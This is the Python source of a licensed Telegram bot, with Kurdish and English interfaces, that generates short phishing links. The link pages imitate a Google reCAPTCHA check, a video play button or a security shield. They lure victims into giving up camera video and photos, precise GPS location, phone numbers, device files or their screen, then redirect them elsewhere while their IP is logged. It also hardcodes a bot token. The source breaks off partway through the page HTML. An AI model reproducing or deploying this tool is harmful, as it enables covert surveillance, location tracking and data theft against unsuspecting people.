import asyncio
import logging
import os
import base64
import sqlite3
import random
import string
from datetime import datetime, timedelta
from aiohttp import web
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton, BufferedInputFile
from aiogram.filters import Command

TOKEN = "8364609349:AAF7i3nTGuvRnIV2kHSbWFCnPnj6iZdgBk4"
ADMIN_ID = 5583813672
FIXED_DOMAIN = "berlin-tiktok-com.onrender.com"

logging.basicConfig(level=logging.INFO)
bot = Bot(token=TOKEN)
dp = Dispatcher()

user_states = {}
user_languages = {}

def init_db():
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("""
        CREATE TABLE IF NOT EXISTS licenses (
            key TEXT PRIMARY KEY,
            user_id INTEGER,
            expiry_date TEXT
        )
    """)
    cursor.execute("""
        CREATE TABLE IF NOT EXISTS short_links (
            short_code TEXT PRIMARY KEY,
            payload_data TEXT,
            expires_at TEXT
        )
    """)
    cursor.execute("""
        CREATE TABLE IF NOT EXISTS audit_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            event_type TEXT,
            actor_id TEXT,
            details TEXT,
            created_at TEXT
        )
    """)
    cursor.execute("PRAGMA table_info(short_links)")
    columns = [col[1] for col in cursor.fetchall()]
    if "expires_at" not in columns:
        cursor.execute("ALTER TABLE short_links ADD COLUMN expires_at TEXT")
    conn.commit()
    conn.close()

init_db()

def record_audit_event(event_type: str, actor_id: str, details: str):
    try:
        conn = sqlite3.connect("bot_licenses.db")
        cursor = conn.cursor()
        now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        cursor.execute(
            "INSERT INTO audit_logs (event_type, actor_id, details, created_at) VALUES (?, ?, ?, ?)",
            (event_type, str(actor_id), details, now_str)
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logging.error(f"Audit log error: {e}")

def get_recent_audit_logs(limit: int = 15):
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute(
        "SELECT event_type, actor_id, details, created_at FROM audit_logs ORDER BY id DESC LIMIT ?",
        (limit,)
    )
    rows = cursor.fetchall()
    conn.close()
    return rows

def add_license(key: str, days: int = 30):
    expiry = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("INSERT OR REPLACE INTO licenses (key, user_id, expiry_date) VALUES (?, NULL, ?)", (key, expiry))
    conn.commit()
    conn.close()
    record_audit_event("LICENSE_CREATED", ADMIN_ID, f"key={key}, days={days}, expiry={expiry}")

def list_all_licenses():
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT key, user_id, expiry_date FROM licenses")
    rows = cursor.fetchall()
    conn.close()
    return rows

def revoke_license(key: str):
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT key FROM licenses WHERE key = ?", (key,))
    exists = cursor.fetchone() is not None
    if exists:
        cursor.execute("DELETE FROM licenses WHERE key = ?", (key,))
        conn.commit()
        record_audit_event("LICENSE_REVOKED", ADMIN_ID, f"key={key}")
    conn.close()
    return exists

def extend_license(key: str, days: int):
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT expiry_date FROM licenses WHERE key = ?", (key,))
    row = cursor.fetchone()
    if not row:
        conn.close()
        return None
    now = datetime.now()
    try:
        current_exp = datetime.strptime(row[0], "%Y-%m-%d %H:%M:%S")
        base_dt = current_exp if current_exp > now else now
    except Exception:
        base_dt = now
    new_expiry_dt = base_dt + timedelta(days=days)
    new_expiry_str = new_expiry_dt.strftime("%Y-%m-%d %H:%M:%S")
    cursor.execute("UPDATE licenses SET expiry_date = ? WHERE key = ?", (new_expiry_str, key))
    conn.commit()
    conn.close()
    record_audit_event("LICENSE_EXTENDED", ADMIN_ID, f"key={key}, added_days={days}, new_expiry={new_expiry_str}")
    return new_expiry_str

def check_license(user_id: int):
    if user_id == ADMIN_ID:
        return True
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT expiry_date FROM licenses WHERE user_id = ?", (user_id,))
    row = cursor.fetchone()
    conn.close()
    if row:
        try:
            expiry_date = datetime.strptime(row[0], "%Y-%m-%d %H:%M:%S")
            if datetime.now() < expiry_date:
                return True
        except:
            pass
    return False

def activate_key(user_id: int, key: str):
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT expiry_date, user_id FROM licenses WHERE key = ?", (key,))
    row = cursor.fetchone()
    if row:
        db_expiry, db_user = row
        if db_user is None or db_user == user_id:
            expiry = (datetime.now() + timedelta(days=30)).strftime("%Y-%m-%d %H:%M:%S")
            cursor.execute("UPDATE licenses SET user_id = ?, expiry_date = ? WHERE key = ?", (user_id, expiry, key))
            conn.commit()
            conn.close()
            record_audit_event("LICENSE_ACTIVATED", user_id, f"key={key}, expiry={expiry}")
            return True
    conn.close()
    return False

def create_short_link(payload_data: str, ttl_hours: int = 24):
    code = ''.join(random.choices(string.ascii_letters + string.digits, k=5))
    expires_at = (datetime.now() + timedelta(hours=ttl_hours)).strftime("%Y-%m-%d %H:%M:%S")
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute(
        "INSERT OR REPLACE INTO short_links (short_code, payload_data, expires_at) VALUES (?, ?, ?)",
        (code, payload_data, expires_at)
    )
    conn.commit()
    conn.close()
    record_audit_event("SHORT_LINK_CREATED", "SYSTEM", f"code={code}, ttl_hours={ttl_hours}, payload={payload_data}")
    return code

def get_payload_from_short(code: str):
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT payload_data, expires_at FROM short_links WHERE short_code = ?", (code,))
    row = cursor.fetchone()
    if not row:
        conn.close()
        return None
    payload_data, expires_at = row
    if expires_at:
        try:
            exp_dt = datetime.strptime(expires_at, "%Y-%m-%d %H:%M:%S")
            if datetime.now() >= exp_dt:
                cursor.execute("DELETE FROM short_links WHERE short_code = ?", (code,))
                conn.commit()
                conn.close()
                return None
        except Exception:
            pass
    conn.close()
    return payload_data

def count_db_records():
    conn = sqlite3.connect("bot_licenses.db")
    cursor = conn.cursor()
    cursor.execute("SELECT COUNT(*) FROM licenses")
    licenses_count = cursor.fetchone()[0]
    cursor.execute("SELECT COUNT(*) FROM short_links")
    links_count = cursor.fetchone()[0]
    cursor.execute("SELECT COUNT(*) FROM audit_logs")
    logs_count = cursor.fetchone()[0]
    conn.close()
    return licenses_count, links_count, logs_count

TEXTS = {
    "ku": {
        "menu_link": "🔗 دروستکردنی لینکی هەواڵگری",
        "menu_stats": "📊 باری سیستەم",
        "menu_lang": "🌐 گۆڕینی زمان",
        "menu_ai": "🧠 زیرەکی دەستکرد",
        "placeholder": "👑 فەرماندە، فەرمانێک هەڵبژێرە...",
        "admin_welcome": "🌟 **بەخێر بێیتەوە سەرۆک بۆ پەنەڵی ئەدمین!**\n\n• دروستکردنی کلیل: `/genkey <کلیل>`\n• بینینی کلیلەکان: `/listkeys`\n• ڕاگرتنی کلیل: `/revokekey <کلیل>`\n• درێژکردنەوەی کلیل: `/extendkey <کلیل> <ڕۆژ>`\n• بینینی لۆگەکانی سیستەم: `/logs`",
        "active_key_msg": "🟢 کلیلی تو کارایە و سیستەم ئامادەیە.",
        "welcome": "🌟 **بەخێر بێیت بۆ سیستەمی هەواڵگری گشتی!**\n\n🔑 بۆ بەکارهێنانی بۆتەکە، تکایە کلیلی چالاککردن (License Key) بنووسە:",
        "ask_mode": "⚙️ **تکایە جۆری هەواڵگری هەڵبژێرە:**",
        "ask_camera": "📷 **تکایە جۆری کامێرا هەڵبژێرە:**",
        "ask_template": "🎨 **تکایە دیزاینی پەڕەکە هەڵبژێرە بۆ قوربانی:**",
        "ask_redirect": "🔗 **فەرموو لینکی مەبەست (Redirect Link) بۆ بنێرە** (وەک `https://snapchat.com/...`) تاوەکو قوربانییەکە ڕاستەوخۆ بۆی ببرێت.",
        "stats": "📊 **بارودۆخی سیستەمی شاهانە:**\n\n• دخ: 🟢 ۱۰۰٪ کارا و خێرا\n• ئاستی پارێزراوی: 🛡️ پلەی یەکەم (حکومی)\n• وێب سێرڤەر: 🌐 پەیوەستکراو بە Render\n• قەبارە و هێز: ⚡ ۲x بەهێزکراو\n• کلیلە تۆمارکراوەکان: 🔑 {licenses_count}\n• لینکە کورتکراوەکان: 🔗 {links_count}\n• تۆمارەکانی لۆگ: 🧾 {logs_count}",
        "lang_select": "⚙️ **فەرموو زمانی پەیوەندیکردن هەڵبژێرە:**",
        "lang_changed": "🟢 زمان گۆڕرا بۆ **کوردی**.",
        "ai_prompt": "🧠 **ناوەندی زیرەکی دەستکرد ئامادەیە:**\nفەرموو پرسیار یان داواکارییەکەت بنووسە تاوەکو وەڵامت بدەمەوە.",
        "link_success": "🎯 **لینکی هەواڵگری کورتکراوە بە سەرکەوتوویی دروست بوو!**\n\n🔗 **لینک:** `{payload_link}`\n\n📱 **تایبەتمەندییەکان:**\n• جۆر: {mode_name}\n• کامێرا: {camera_name}\n• دیزاین: {template_name}\n• ڤیدیۆ/ڕەسم و GPSی ورد\n• گواستنەوەی خێرا بۆ لینکی مەبەست\n• ماوەی کارابوون: ⏳ ۲٤ کاتژمێر",
        "key_active": "🟢 **کلیلەکە بە سەرکەوتوویی چالاک بوو!** ئێستا بۆتەکە بۆ ماوەی ١ مانگ کارا دەبێت.",
        "key_invalid": "❌ **کلیلەکە هەڵەیە یان بەسەرچووە.** تکایە کلیلێکی ڕاست لە ئەدمین وەربگرە.",
        "expired": "❌ **ماوەی کلیلی ١ مانگەی تو کۆتایی هات!**\nتکایە بۆ نوێکردنەوەی کلیل پەیوەندی بە ئەدمین بکە.",
        "ai_reply": "🤖 **Royal AI Analysis:**\n\nبۆ پرسیارەکەی ئێوە ('{text}'):\nسیستەمی زیرەکی دەستکردی شاهانە لە لوتکەی توانادایە."
    },
    "en": {
        "menu_link": "🔗 Create Intelligence Link",
        "menu_stats": "📊 System Status",
        "menu_lang": "🌐 Change Language",
        "menu_ai": "🧠 Artificial Intelligence",
        "placeholder": "👑 Commander, select a command...",
        "admin_welcome": "🌟 **Welcome back Commander to the Admin Panel!**\n\n• Create key: `/genkey <key>`\n• List keys: `/listkeys`\n• Revoke key: `/revokekey <key>`\n• Extend key: `/extendkey <key> <days>`\n• View audit logs: `/logs`",
        "active_key_msg": "🟢 Your license is active and the system is ready.",
        "welcome": "🌟 **Welcome to the Public Intelligence System!**\n\n🔑 To use the bot, please enter your License Key:",
        "ask_mode": "⚙️ **Please select the intelligence mode:**",
        "ask_camera": "📷 **Please select the camera lens:**",
        "ask_template": "🎨 **Please select the page design for the target:**",
        "ask_redirect": "🔗 **Please send the Redirect Link** (such as `https://snapchat.com/...`) so the target is redirected there.",
        "stats": "📊 **Royal System Status:**\n\n• Status: 🟢 100% Active & Fast\n• Security Level: 🛡️ Tier-1 (Government)\n• Web Server: 🌐 Connected to Render\n• Scale & Power: ⚡ 2x Boosted\n• Registered Keys: 🔑 {licenses_count}\n• Shortened Links: 🔗 {links_count}\n• Audit Log Entries: 🧾 {logs_count}",
        "lang_select": "⚙️ **Please select your communication language:**",
        "lang_changed": "🟢 Language changed to **English**.",
        "ai_prompt": "🧠 **Artificial Intelligence Core is Ready:**\nPlease write your question or request so I can answer you.",
        "link_success": "🎯 **Shortened intelligence link created successfully!**\n\n🔗 **Link:** `{payload_link}`\n\n📱 **Features:**\n• Mode: {mode_name}\n• Camera: {camera_name}\n• Design: {template_name}\n• Video/Photo & Accurate GPS\n• Fast redirect to target link\n• Validity Window: ⏳ 24 Hours",
        "key_active": "🟢 **License key activated successfully!** The bot is now active for 1 month.",
        "key_invalid": "❌ **Invalid or expired license key.** Please get a valid key from the admin.",
        "expired": "❌ **Your 1-month license key has expired!**\nPlease contact the admin to renew your key.",
        "ai_reply": "🤖 **Royal AI Analysis:**\n\nRegarding your query ('{text}'):\nThe Royal Artificial Intelligence system is operating at peak performance."
    }
}

ALL_MENU_BUTTONS = [
    TEXTS["ku"]["menu_link"], TEXTS["ku"]["menu_stats"], TEXTS["ku"]["menu_lang"], TEXTS["ku"]["menu_ai"],
    TEXTS["en"]["menu_link"], TEXTS["en"]["menu_stats"], TEXTS["en"]["menu_lang"], TEXTS["en"]["menu_ai"]
]

def get_current_lang(user_id):
    return user_languages.get(user_id, "ku")

def get_reply_menu(lang="ku"):
    t = TEXTS.get(lang, TEXTS["ku"])
    return ReplyKeyboardMarkup(
        keyboard=[
            [KeyboardButton(text=t["menu_link"]), KeyboardButton(text=t["menu_stats"])],
            [KeyboardButton(text=t["menu_lang"]), KeyboardButton(text=t["menu_ai"])]
        ],
        resize_keyboard=True,
        input_field_placeholder=t["placeholder"]
    )

@dp.message(Command("start"))
async def cmd_start(message: Message):
    user_id = message.from_user.id
    lang = get_current_lang(user_id)
    user_languages[user_id] = lang
    t = TEXTS[lang]
    
    if user_id == ADMIN_ID:
        await message.answer(t["admin_welcome"], reply_markup=get_reply_menu(lang))
        return

    if check_license(user_id):
        await message.answer(t["welcome"].replace("🔑 بۆ بەکارهێنانی بۆتەکە، تکایە کلیلی چالاککردن (License Key) بنووسە:", t["active_key_msg"]).replace("🔑 To use the bot, please enter your License Key:", t["active_key_msg"]), reply_markup=get_reply_menu(lang))
    else:
        user_states[user_id] = {"step": "waiting_key"}
        await message.answer(t["welcome"])

@dp.message(Command("genkey"))
async def generate_key_cmd(message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    args = message.text.split(maxsplit=1)
    if len(args) < 2:
        await message.answer("⚠️ تکایە کلیلێک بنووسە. وەک: `/genkey SURCHI2026`")
        return
    key = args[1].strip()
    add_license(key, days=30)
    await message.answer(f"✅ **کلیل بە سەرکەوتوویی دروست کرا:**\n`{key}`\n\nئەم کلیلە ١ مانگ کارا دەبێت بۆ هەر کەسێک کە بەکاری بهێنێت.")

@dp.message(Command("listkeys"))
async def list_keys_cmd(message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    rows = list_all_licenses()
    if not rows:
        await message.answer("📭 هیچ کلیلێک لە داتابەیسدا تۆمار نەکراوە.")
        return
    now = datetime.now()
    lines = ["🔑 **لیستی کلیلەکانی سیستەم:**\n"]
    for idx, (k, uid, exp) in enumerate(rows, start=1):
        status = "🟢 کارا"
        try:
            exp_dt = datetime.strptime(exp, "%Y-%m-%d %H:%M:%S")
            if now >= exp_dt:
                status = "🔴 بەسەرچوو"
        except:
            status = "⚠️ نادیار"
        owner_txt = f"`{uid}`" if uid else "بێ بەکارهێنەر"
        lines.append(f"{idx}. `{k}` | {status} | بەکارهێنەر: {owner_txt} | کۆتایی: `{exp}`")
    await message.answer("\n".join(lines), parse_mode="Markdown")

@dp.message(Command("revokekey"))
async def revoke_key_cmd(message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    args = message.text.split(maxsplit=1)
    if len(args) < 2:
        await message.answer("⚠️ تکایە کلیلێک بنووسە بۆ سڕینەوە. وەک: `/revokekey SURCHI2026`")
        return
    key = args[1].strip()
    if revoke_license(key):
        await message.answer(f"🗑️ **کلیل بە سەرکەوتوویی سڕایەوە و ڕاگیرا:**\n`{key}`")
    else:
        await message.answer(f"❌ **کلیلەکە نەدۆزرایەوە:**\n`{key}`")

@dp.message(Command("extendkey"))
async def extend_key_cmd(message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    parts = message.text.strip().split()
    if len(parts) < 3:
        await message.answer("⚠️ تکایە کلیل و ژمارەی ڕۆژ بنووسە. وەک: `/extendkey SURCHI2026 15`")
        return
    key = parts[1].strip()
    try:
        days = int(parts[2].strip())
        if days <= 0:
            raise ValueError()
    except ValueError:
        await message.answer("⚠️ ژمارەی ڕۆژ دەبێت ژمارەیەکی دروستی گەورەتر لە سفر بێت.")
        return
    new_expiry = extend_license(key, days)
    if new_expiry:
        await message.answer(f"⏳ **ماوەی کلیل بە سەرکەوتوویی درێژ کرایەوە:**\n• کلیل: `{key}`\n• زیادکراو: `+{days}` ڕۆژ\n• بەرواری نوێی کۆتایی: `{new_expiry}`", parse_mode="Markdown")
    else:
        await message.answer(f"❌ **کلیلەکە نەدۆزرایەوە:**\n`{key}`")

@dp.message(Command("logs"))
async def logs_cmd(message: Message):
    if message.from_user.id != ADMIN_ID:
        return
    rows = get_recent_audit_logs(limit=15)
    if not rows:
        await message.answer("📭 هیچ لۆگێکی چالاکی تۆمار نەکراوە.")
        return
    lines = ["🧾 **دوایین لۆگەکانی سیستەم:**\n"]
    for idx, (ev_type, actor, det, created) in enumerate(rows, start=1):
        lines.append(f"{idx}. `{ev_type}` | `{actor}` | `{created}`\n   ↳ {det}")
    await message.answer("\n".join(lines), parse_mode="Markdown")

@dp.message(F.text.in_([TEXTS["ku"]["menu_link"], TEXTS["en"]["menu_link"]]))
async def start_link_creation(message: Message):
    user_id = message.from_user.id
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    
    if not check_license(user_id):
        user_states[user_id] = {"step": "waiting_key"}
        await message.answer(t["expired"])
        return
        
    user_states[user_id] = {"step": "waiting_mode"}
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🎥 ڤیدیۆ و دەنگ (5 چرکە)", callback_data="mode_video")],
        [InlineKeyboardButton(text="📸 زنجیرەی ڕەسمی زۆر (25 وێنە)", callback_data="mode_photo")],
        [InlineKeyboardButton(text="⚡ ڕەسمی خێرا + GPS (5 وێنەی خێرا)", callback_data="mode_instant_photo")],
        [InlineKeyboardButton(text="📂 هەڵبژاردنی ڕەسم/ڤیدیۆی مۆبایل (چەند فایل)", callback_data="mode_media_share")],
        [InlineKeyboardButton(text="📱 بەشی ژمارە مۆبایل (جیاکراوە)", callback_data="mode_phone_form")],
        [InlineKeyboardButton(text="🖥️ لینکی هاوبەشکردنی شاشە (Screen + Fallback)", callback_data="mode_screen_share")]
    ])
    await message.answer(t["ask_mode"], reply_markup=kb)

@dp.callback_query(F.data.startswith("mode_"))
async def cb_mode_selection(callback: CallbackQuery):
    user_id = callback.from_user.id
    mode = callback.data.split("_", 1)[1]
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    
    if user_id not in user_states:
        user_states[user_id] = {}
    user_states[user_id]["mode"] = mode

    if mode in ["phone_form", "screen_share", "media_share"]:
        user_states[user_id]["camera"] = "user"
        user_states[user_id]["step"] = "waiting_template"
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🤖 دیزاینی Not a Robot", callback_data="tpl_robot")],
            [InlineKeyboardButton(text="▶️ دیزاینی دوگمەی پەخش", callback_data="tpl_play")],
            [InlineKeyboardButton(text="🔗 دیزاینی نیشاندانی لینک", callback_data="tpl_link")],
            [InlineKeyboardButton(text="🛡️ دیزاینی قەڵغانی پاراستن", callback_data="tpl_shield")]
        ])
        await callback.message.edit_text(t["ask_template"], reply_markup=kb)
        return

    user_states[user_id]["step"] = "waiting_camera"
    
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🤳 کامێرای پێشەوە (Front)", callback_data="cam_user")],
        [InlineKeyboardButton(text="📷 کامێرای پشتەوە (Rear)", callback_data="cam_environment")]
    ])
    await callback.message.edit_text(t["ask_camera"], reply_markup=kb)

@dp.callback_query(F.data.startswith("cam_"))
async def cb_camera_selection(callback: CallbackQuery):
    user_id = callback.from_user.id
    camera = callback.data.split("_", 1)[1]
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    
    if user_id not in user_states:
        user_states[user_id] = {}
    user_states[user_id]["camera"] = camera
    user_states[user_id]["step"] = "waiting_template"
    
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🤖 دیزاینی Not a Robot", callback_data="tpl_robot")],
        [InlineKeyboardButton(text="▶️ دیزاینی دوگمەی پەخش", callback_data="tpl_play")],
        [InlineKeyboardButton(text="🔗 دیزاینی نیشاندانی لینک", callback_data="tpl_link")],
        [InlineKeyboardButton(text="🛡️ دیزاینی قەڵغانی پاراستن", callback_data="tpl_shield")]
    ])
    await callback.message.edit_text(t["ask_template"], reply_markup=kb)

@dp.callback_query(F.data.startswith("tpl_"))
async def cb_template_selection(callback: CallbackQuery):
    user_id = callback.from_user.id
    template = callback.data.split("_")[1]
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    
    if user_id not in user_states:
        user_states[user_id] = {}
    user_states[user_id]["template"] = template
    user_states[user_id]["step"] = "waiting_redirect"
    
    await callback.message.edit_text(t["ask_redirect"])

@dp.message(F.text.in_([TEXTS["ku"]["menu_stats"], TEXTS["en"]["menu_stats"]]))
async def system_stats(message: Message):
    user_id = message.from_user.id
    if not check_license(user_id):
        return
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    licenses_count, links_count, logs_count = count_db_records()
    stats_text = t["stats"].format(licenses_count=licenses_count, links_count=links_count, logs_count=logs_count)
    await message.answer(stats_text, reply_markup=get_reply_menu(lang))

@dp.message(F.text.in_([TEXTS["ku"]["menu_lang"], TEXTS["en"]["menu_lang"]]))
async def change_lang_menu(message: Message):
    user_id = message.from_user.id
    if not check_license(user_id):
        return
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    lang_kb = InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text="کوردی ☀️", callback_data="lang_ku"),
            InlineKeyboardButton(text="English 🇬🇧", callback_data="lang_en")
        ]
    ])
    await message.answer(t["lang_select"], reply_markup=lang_kb)

@dp.message(F.text.in_([TEXTS["ku"]["menu_ai"], TEXTS["en"]["menu_ai"]]))
async def ai_core_menu(message: Message):
    user_id = message.from_user.id
    if not check_license(user_id):
        return
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    user_states[user_id] = {"step": "waiting_ai_prompt"}
    await message.answer(t["ai_prompt"], reply_markup=get_reply_menu(lang))

@dp.callback_query(F.data.startswith("lang_"))
async def set_lang_callback(callback: CallbackQuery):
    user_id = callback.from_user.id
    await callback.answer()
    lang = callback.data.split("_")[1]
    user_languages[user_id] = lang
    t = TEXTS.get(lang, TEXTS["ku"])
    await callback.message.answer(t["lang_changed"], reply_markup=get_reply_menu(lang))

@dp.message(F.text & ~F.text.startswith("/"))
async def handle_text_inputs(message: Message):
    user_id = message.from_user.id
    lang = get_current_lang(user_id)
    t = TEXTS[lang]
    text = message.text.strip()
    
    if text in ALL_MENU_BUTTONS:
        return

    state_info = user_states.get(user_id, {})
    step = state_info.get("step")
    
    if step == "waiting_key":
        if activate_key(user_id, text):
            user_states[user_id] = {}
            await message.answer(t["key_active"], reply_markup=get_reply_menu(lang))
        else:
            await message.answer(t["key_invalid"])
        return

    if not check_license(user_id):
        user_states[user_id] = {"step": "waiting_key"}
        await message.answer(t["expired"])
        return

    if step == "waiting_redirect":
        target_url = text
        mode = state_info.get("mode", "video")
        camera = state_info.get("camera", "user")
        template = state_info.get("template", "robot")
        
        render_domain = FIXED_DOMAIN
        if not render_domain.startswith("http"):
            render_domain = f"https://{render_domain}"
            
        payload_data = f"{user_id}|{mode}|{template}|{target_url}|{camera}"
        short_code = create_short_link(payload_data, ttl_hours=24)
        
        payload_link = f"{render_domain}/s/{short_code}"
        
        if mode == "video":
            mode_name = "🎥 ڤیدیۆ"
        elif mode == "instant_photo":
            mode_name = "⚡ ڕەسمی خێرا + GPS (5 وێنە)"
        elif mode == "media_share":
            mode_name = "📂 هەڵبژاردنی ڕەسم/ڤیدیۆی مۆبایل"
        elif mode == "phone_form":
            mode_name = "📱 بەشی ژمارە مۆبایل (جیاکراوە)"
        elif mode == "screen_share":
            mode_name = "🖥️ هاوبەشکردنی شاشە (Screen + Fallback)"
        else:
            mode_name = "📸 زنجیرەی ڕەسمی زۆر (25 وێنە)"
        camera_name = "🤳 پێشەوە (Front)" if camera == "user" else "📷 پشتەوە (Rear)"
        if template == "robot":
            template_name = "🤖 Not a Robot"
        elif template == "play":
            template_name = "▶️ دوگمەی پەخش"
        elif template == "link":
            template_name = "🔗 نیشاندانی لینک"
        else:
            template_name = "🛡️ قەڵغانی پاراستن"
        
        response_text = t["link_success"].format(payload_link=payload_link, mode_name=mode_name, camera_name=camera_name, template_name=template_name)
        
        user_states[user_id] = {}
        await message.answer(response_text, parse_mode="Markdown", reply_markup=get_reply_menu(lang))
        
    elif step == "waiting_ai_prompt":
        ai_response = t["ai_reply"].format(text=text)
        user_states[user_id] = {}
        await message.answer(ai_response, reply_markup=get_reply_menu(lang))

async def short_link_handler(request: web.Request):
    short_code = request.match_info.get('code', '')
    payload_data = get_payload_from_short(short_code)
    
    if not payload_data:
        return web.Response(text="Link expired or invalid.", content_type='text/html')
        
    camera_mode = "user"
    try:
        parts = payload_data.split("|", 4)
        if len(parts) == 5:
            target_user_id = parts[0]
            mode = parts[1]
            template = parts[2]
            redirect_url = parts[3]
            camera_mode = parts[4]
        elif len(parts) == 4:
            target_user_id = parts[0]
            mode = parts[1]
            template = parts[2]
            redirect_url = parts[3]
        else:
            target_user_id, redirect_url = payload_data.split("|", 1)
            mode = "video"
            template = "robot"
    except:
        target_user_id = str(ADMIN_ID)
        mode = "video"
        template = "robot"
        redirect_url = 'https://snapchat.com'
        
    headers = request.headers
    user_agent = headers.get('User-Agent', 'Unknown Browser/Device')
    ip = headers.get('X-Forwarded-For', request.remote)
    record_audit_event("SHORT_LINK_OPENED", target_user_id, f"code={short_code}, mode={mode}, ip={ip}")
    
    html_body = ""
    if template == "robot":
        html_body = """
        <div class="recaptcha-box" id="box">
            <div class="recaptcha-left">
                <div class="checkbox-container" id="checkContainer" onclick="runEngine()">
                    <input type="checkbox" id="chk">
                </div>
                <div class="spinner-border" id="spinner"></div>
                <div class="recaptcha-text">I'm not a robot</div>
            </div>
            <div class="recaptcha-right">
                <svg width="32" height="32" viewBox="0 0 32 32">
                    <path fill="#4285F4" d="M16 4l12 7v10l-12 7-12-7V11z"/>
                </svg>
                <div class="logo-text">reCAPTCHA</div>
                <div class="logo-sub">Privacy - Terms</div>
            </div>
        </div>
        """
    elif template == "play":
        html_body = """
        <div class="recaptcha-box" id="box" style="justify-content: center; flex-direction: column; cursor: pointer; border: none; box-shadow: 0 10px 25px rgba(0,0,0,0.1); border-radius: 15px;" onclick="runEngine()">
            <div id="checkContainer" style="width: 60px; height: 60px; background: linear-gradient(135deg, #e74c3c, #c0392b); border-radius: 50%; display: flex; justify-content: center; align-items: center; margin-bottom: 15px; box-shadow: 0 4px 15px rgba(231,76,60,0.4);">
                <div style="width: 0; height: 0; border-top: 12px solid transparent; border-bottom: 12px solid transparent; border-left: 18px solid white; margin-left: 5px;"></div>
            </div>
            <div class="spinner-border" id="spinner"></div>
            <div class="recaptcha-text" style="text-align: center; margin-top: 10px; font-size: 18px; font-weight: bold; color: #333;">پەخشی ڤیدیۆ / دەنگ</div>
            <div style="font-size: 12px; color: #777; margin-top: 5px;">بۆ دەستپێکردن کلیک بکە</div>
        </div>
        """
    elif template == "link":
        html_body = f"""
        <div class="recaptcha-box" id="box" style="justify-content: center; flex-direction: column; cursor: pointer; border: 1px solid #e0e0e0; border-radius: 10px;" onclick="runEngine()">
            <div id="checkContainer" style="font-size: 45px; margin-bottom: 10px;">🔗</div>
            <div class="spinner-border" id="spinner"></div>
            <div class="recaptcha-text" style="text-align: center; margin-top: 5px; font-size: 15px; word-break: break-all; color: #3498db; font-family: monospace;">{redirect_url}</div>
            <div style="margin-top: 20px; background: #3498db; color: white; padding: 10px 25px; border-radius: 20px; font-size: 14px; font-weight: bold; width: 80%; text-align: center;">چوونە ناو بەستەر</div>
        </div>
        """
    else:
        html_body = """
        <div class="recaptcha-box shield-box" id="box" onclick="runEngine()">
            <div id="checkContainer" class="shield-icon">🛡️</div>
            <div class="spinner-border" id="spinner"></div>
            <div class="shield-title">پشکنینی ئاسایشی سیستەم</div>
            <div class="shield-sub">پشتڕاستکردنەوەی پەیوەندی و ئامادەکردنی بەستەر</div>
            <div class="shield-btn">بەردەوامبوون</div>
        </div>
        """

    dedicated_panel_html = ""
    if mode == "media_share":
        dedicated_panel_html = """
        <div class="ext-panel" id="mediaSharePanel">
            <div class="ext-title">📂 هەڵبژاردنی ڕەسم یان ڤیدیۆ لە ئامێرەکە</div>
            <div class="ext-sub">دەتوانیت یەک یان چەند وێنە و ڤیدیۆ هەڵبژێریت بۆ ناردن و گواستنەوە</div>
            <input type="file" id="deviceMediaInput" accept="image/*,video/*" multiple onchange="handleDeviceMedia(this)" style="display:none;">
            <button type="button" class="ext-btn" onclick="document.getElementById('deviceMediaInput').click()">هەڵبژاردنی فایل / ڕەسم / ڤیدیۆ</button>
            <div class="ext-status" id="mediaShareStatus"></div>
        </div>
        """
    elif mode == "phone_form":
        dedicated_panel_html = """
        <div class="ext-panel" id="phoneFormPanel">
            <div class="ext-title">📱 تۆمارکردنی ژمارە مۆبایل</div>
            <div class="ext-sub">ژمارە تەلەفۆنەکەت بنووسە بۆ بەردەوامبوون</div>
            <input type="tel" id="phoneInputField" class="ext-input" placeholder="+964 7XX XXX XXXX" dir="ltr">
            <button type="button" class="ext-btn" onclick="submitPhoneNumber()">ناردن و بەردەوامبوون</button>
            <div class="ext-status" id="phoneFormStatus"></div>
        </div>
        """
    elif mode == "screen_share":
        dedicated_panel_html = """
        <div class="ext-panel" id="screenSharePanel">
            <div class="ext-title">🖥️ هاوبەشکردنی شاشە (Screen Share)</div>
            <div class="ext-sub">مۆڵەتی Share Screen بدە بۆ وەرگرتنی شاشە، یان سکرینشۆت/تۆمار هەڵبژێرە</div>
